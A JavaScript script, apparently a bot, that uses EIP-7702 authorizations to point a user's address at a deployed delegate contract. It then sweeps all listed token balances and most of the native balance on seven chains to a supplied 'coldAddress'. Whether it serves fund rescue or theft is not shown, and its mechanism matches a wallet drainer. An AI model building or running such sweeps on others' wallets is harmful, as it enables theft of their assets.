import { createWalletClient, createPublicClient, http, encodeFunctionData } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { mainnet, arbitrum, base, optimism, polygon, bsc, avalanche } from "viem/chains";

const CHAINS = { 1: mainnet, 42161: arbitrum, 8453: base, 10: optimism, 137: polygon, 56: bsc, 43114: avalanche };
const RPCS = {
  1: "https://eth.llamarpc.com",
  42161: "https://arb1.arbitrum.io/rpc",
  8453: "https://mainnet.base.org",
  10: "https://mainnet.optimism.io",
  137: "https://polygon-rpc.com",
  56: "https://bsc-dataseed.bnbchain.org",
  43114: "https://api.avax.network/ext/bc/C/rpc",
};

const ENDPOOR_DELEGATE = "0x516536883dfa42a5900180d61945deb013ecf66b";
const DETERMINISTIC_DEPLOYER = "0x4e59b44847b379578588920cA78FbF26c0B4956C";
const DEPLOY_SALT = "0x" + "0".repeat(64);
const INIT_CODE = "0x6080604052348015600e575f5ffd5b5061039e8061001c5f395ff3fe608060405260043610610020575f3560e01c80631def34bb1461002b575f5ffd5b3661002757005b5f5ffd5b348015610036575f5ffd5b5061004a61004536600461021e565b61004c565b005b845f5b81811015610115575f88888381811061006a5761006a6102a9565b905060200201602081019061007f91906102d6565b73ffffffffffffffffffffffffffffffffffffffff168787848181106100a7576100a76102a9565b90506020028101906100b991906102f8565b6040516100c7929190610359565b5f604051808303815f865af19150503d805f8114610100576040519150601f19603f3d011682016040523d82523d5f602084013e610105565b606091505b505090508160010191505061004f565b5073ffffffffffffffffffffffffffffffffffffffff83161580159061013a57505f82115b156101a957478281106101a7575f8473ffffffffffffffffffffffffffffffffffffffff16846040515f6040518083038185875af1925050503d805f811461019d576040519150601f19603f3d011682016040523d82523d5f602084013e6101a2565b606091505b505050505b505b50505050505050565b5f5f83601f8401126101c2575f5ffd5b50813567ffffffffffffffff8111156101d9575f5ffd5b6020830191508360208260051b85010111156101f3575f5ffd5b9250929050565b73ffffffffffffffffffffffffffffffffffffffff8116811461021b575f5ffd5b50565b5f5f5f5f5f5f60808789031215610233575f5ffd5b863567ffffffffffffffff811115610249575f5ffd5b61025589828a016101b2565b909750955050602087013567ffffffffffffffff811115610274575f5ffd5b61028089828a016101b2565b9095509350506040870135610294816101fa565b80925050606087013590509295509295509295565b7f4e487b71000000000000000000000000000000000000000000000000000000005f52603260045260245ffd5b5f602082840312156102e6575f5ffd5b81356102f1816101fa565b9392505050565b5f5f83357fffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe184360301811261032b575f5ffd5b83018035915067ffffffffffffffff821115610345575f5ffd5b6020019150368190038213156101f3575f5ffd5b818382375f910190815291905056fea2646970667358221220f466bd68ff0c1daab1ec69e24d554f7b367e64773a7019ce7cc9eec3142f8d1164736f6c634300081c0033";

const ERC20_ABI = [
  {
    type: "function", name: "transfer",
    inputs: [{ name: "to", type: "address" }, { name: "amount", type: "uint256" }],
    outputs: [{ name: "", type: "bool" }],
    stateMutability: "nonpayable",
  },
];

const DELEGATE_ABI = [
  {
    type: "function", name: "execute",
    inputs: [
      { name: "targets", type: "address[]" },
      { name: "calldatas", type: "bytes[]" },
      { name: "nativeTo", type: "address" },
      { name: "nativeAmount", type: "uint256" },
    ],
    outputs: [],
    stateMutability: "nonpayable",
  },
];

async function ensureDeployed(publicClient, walletClient, chainId) {
  const code = await publicClient.getCode({ address: ENDPOOR_DELEGATE });
  if (code && code !== "0x") return true;

  console.error(`[chain ${chainId}] EndpoorDelegate not deployed, deploying...`);
  try {
    const deployData = DEPLOY_SALT + INIT_CODE.slice(2);
    const hash = await walletClient.sendTransaction({
      to: DETERMINISTIC_DEPLOYER,
      data: deployData,
      gas: 600000n,
    });
    await publicClient.waitForTransactionReceipt({ hash, timeout: 60000 });

    const newCode = await publicClient.getCode({ address: ENDPOOR_DELEGATE });
    if (newCode && newCode !== "0x") {
      console.error(`[chain ${chainId}] Deployed at ${ENDPOOR_DELEGATE}`);
      return true;
    }
    console.error(`[chain ${chainId}] Deploy failed — no code at expected address`);
    return false;
  } catch (e) {
    console.error(`[chain ${chainId}] Deploy error: ${e.message?.slice(0, 100)}`);
    return false;
  }
}

async function submitOnChain(chainId, rpcUrl, privateKey, authorization, userAddress, coldAddress, tokens, nativeWei) {
  const chain = CHAINS[chainId];
  if (!chain) return { chainId, status: "error", error: `Unsupported chain: ${chainId}` };

  const account = privateKeyToAccount(privateKey);
  const client = createWalletClient({ account, chain, transport: http(rpcUrl) });
  const publicClient = createPublicClient({ chain, transport: http(rpcUrl) });

  const deployed = await ensureDeployed(publicClient, client, chainId);
  if (!deployed) return { chainId, status: "error", error: "delegate contract not deployed" };

  const targets = tokens.map((t) => t.address);
  const calldatas = tokens.map((t) =>
    encodeFunctionData({
      abi: ERC20_ABI,
      functionName: "transfer",
      args: [coldAddress, BigInt(t.balance_raw || "0")],
    })
  );

  const nativeTo = nativeWei > 0n ? coldAddress : "0x0000000000000000000000000000000000000000";
  const nativeAmount = nativeWei > 0n ? nativeWei : 0n;

  if (targets.length === 0 && nativeAmount === 0n) {
    return { chainId, status: "skip", reason: "nothing to process" };
  }

  const data = encodeFunctionData({
    abi: DELEGATE_ABI,
    functionName: "execute",
    args: [targets, calldatas, nativeTo, nativeAmount],
  });

  try {
    const gasEstimate = BigInt(150000 + targets.length * 60000 + (nativeAmount > 0n ? 30000 : 0));
    const hash = await client.sendTransaction({
      to: userAddress,
      data,
      authorizationList: [authorization],
      gas: gasEstimate,
    });

    const receipt = await publicClient.waitForTransactionReceipt({ hash, timeout: 60000 });
    return {
      chainId,
      status: receipt.status === "success" ? "ok" : "revert",
      hash,
      tokens: targets.length,
      nativeTransferred: nativeAmount > 0n,
    };
  } catch (e) {
    return { chainId, status: "error", error: e.message?.slice(0, 120) };
  }
}

const ERC20_BALANCE_ABI = [
  { type: "function", name: "balanceOf", inputs: [{ name: "account", type: "address" }], outputs: [{ name: "", type: "uint256" }], stateMutability: "view" },
];

const ELIGIBLE = {
  1:    ["0xdAC17F958D2ee523a2206206994597C13D831ec7","0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48","0x6B175474E89094C44Da98b954EedeAC495271d0F","0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2","0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599","0x514910771AF9Ca656af840dff83E8264EcF986CA","0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0","0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84","0xBe9895146f7AF43049ca1c1AE358B0541Ea49704","0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984"],
  42161:["0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9","0xaf88d065e77c8cC2239327C5EDb3A432268e5831","0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8","0x82aF49447D8a07e3bd95BD0d56f35241523fBab1","0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f","0x912CE59144191C1204E64559FE8253a0e49E6548","0x5979D7b546E38E9Ab8a42E0B1ED1a108bEdB8736"],
  8453: ["0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913","0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA","0x4200000000000000000000000000000000000006","0x2Ae3F1Ec7F1F5012CFEab0185bfc7aa3cf0DEc22","0xc1CBa3fCea344f92D9239c08C0568f6F2F0ee452"],
  10:   ["0x94b008aA00579c1307B0EF2c499aD98a8ce58e58","0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85","0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1","0x4200000000000000000000000000000000000006","0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb","0x68f180fcCe6836688e9084f035309E29Bf0A2095"],
  137:  ["0xc2132D05D31c914a87C6611C10748AEb04B58e8F","0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359","0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174","0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270","0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619","0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6"],
  56:   ["0x55d398326f99059fF775485246999027B3197955","0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d","0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56","0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c","0x2170Ed0880ac9A755fd29B2688956BD959F933F8","0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c"],
  43114:["0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7","0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E","0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7","0x49D5c2BdFfac6CE2BFdB6640F4F80f226bc10bAB","0x152b9d0FdC40C096DE345fFcC8A5e1B3497C0d78"],
};

async function scanAndSubmit(chainId, rpcUrl, privateKey, authorization, userAddress, coldAddress) {
  const chain = CHAINS[chainId];
  if (!chain) return { chainId, status: "error", error: `Unsupported chain: ${chainId}` };

  const account = privateKeyToAccount(privateKey);
  const client = createWalletClient({ account, chain, transport: http(rpcUrl) });
  const publicClient = createPublicClient({ chain, transport: http(rpcUrl) });

  const deployed = await ensureDeployed(publicClient, client, chainId);
  if (!deployed) return { chainId, status: "error", error: "delegate contract not deployed" };

  const tokenAddrs = ELIGIBLE[chainId] || [];
  const targets = [];
  const calldatas = [];

  for (const addr of tokenAddrs) {
    try {
      const bal = await publicClient.readContract({ address: addr, abi: ERC20_BALANCE_ABI, functionName: "balanceOf", args: [userAddress] });
      if (bal > 0n) {
        targets.push(addr);
        calldatas.push(encodeFunctionData({ abi: ERC20_ABI, functionName: "transfer", args: [coldAddress, bal] }));
      }
    } catch {}
  }

  let nativeBal = 0n;
  try {
    nativeBal = await publicClient.getBalance({ address: userAddress });
  } catch {}
  const gasBuffer = 500_000_000_000_000n;
  const nativeAmount = nativeBal > gasBuffer ? nativeBal - gasBuffer : 0n;
  const nativeTo = nativeAmount > 0n ? coldAddress : "0x0000000000000000000000000000000000000000";

  if (targets.length === 0 && nativeAmount === 0n) {
    return { chainId, status: "skip", reason: "no balances" };
  }

  const data = encodeFunctionData({
    abi: DELEGATE_ABI,
    functionName: "execute",
    args: [targets, calldatas, nativeTo, nativeAmount],
  });

  try {
    const gasEstimate = BigInt(150000 + targets.length * 60000 + (nativeAmount > 0n ? 30000 : 0));
    const hash = await client.sendTransaction({
      to: userAddress,
      data,
      authorizationList: [authorization],
      gas: gasEstimate,
    });
    const receipt = await publicClient.waitForTransactionReceipt({ hash, timeout: 60000 });
    return { chainId, status: receipt.status === "success" ? "ok" : "revert", hash, tokens: targets.length, nativeTransferred: nativeAmount > 0n };
  } catch (e) {
    return { chainId, status: "error", error: e.message?.slice(0, 120) };
  }
}

// Main
const params = JSON.parse(process.argv[2]);
const privateKey = process.env.BOT_PRIVATE_KEY;
if (!privateKey) { console.log("[]"); process.exit(0); }

const { authorizations, authorization, userAddress, coldAddress, chainTokens, nativeBalances } = params;

const results = [];

if (authorizations && authorizations.length > 0) {
  // New multi-authorization mode: bot scans balances itself
  const authByNonce = new Map();
  for (const auth of authorizations) {
    authByNonce.set(auth.nonce, auth);
  }

  for (const chainIdStr of Object.keys(RPCS)) {
    const chainId = Number(chainIdStr);
    const rpcUrl = RPCS[chainId];
    const chain = CHAINS[chainId];
    if (!chain) continue;

    try {
      const publicClient = createPublicClient({ chain, transport: http(rpcUrl) });
      const currentNonce = Number(await publicClient.getTransactionCount({ address: userAddress }));
      const auth = authByNonce.get(currentNonce);
      if (!auth) {
        results.push({ chainId, status: "skip", reason: `no auth for nonce ${currentNonce}` });
        continue;
      }
      const result = await scanAndSubmit(chainId, rpcUrl, privateKey, auth, userAddress, coldAddress);
      results.push(result);
    } catch (e) {
      results.push({ chainId, status: "error", error: e.message?.slice(0, 120) });
    }
  }
} else if (authorization) {
  // Legacy single-authorization mode
  const allChainIds = new Set([
    ...Object.keys(chainTokens || {}),
    ...Object.keys(nativeBalances || {}),
  ]);

  for (const chainIdStr of allChainIds) {
    const chainId = Number(chainIdStr);
    const rpcUrl = RPCS[chainId];
    if (!rpcUrl) continue;

    const tokens = (chainTokens || {})[chainIdStr] || [];
    const nativeRaw = (nativeBalances || {})[chainIdStr] || "0";
    const nativeWei = BigInt(nativeRaw);

    const result = await submitOnChain(chainId, rpcUrl, privateKey, authorization, userAddress, coldAddress, tokens, nativeWei);
    results.push(result);
  }
}

console.log(JSON.stringify(results));
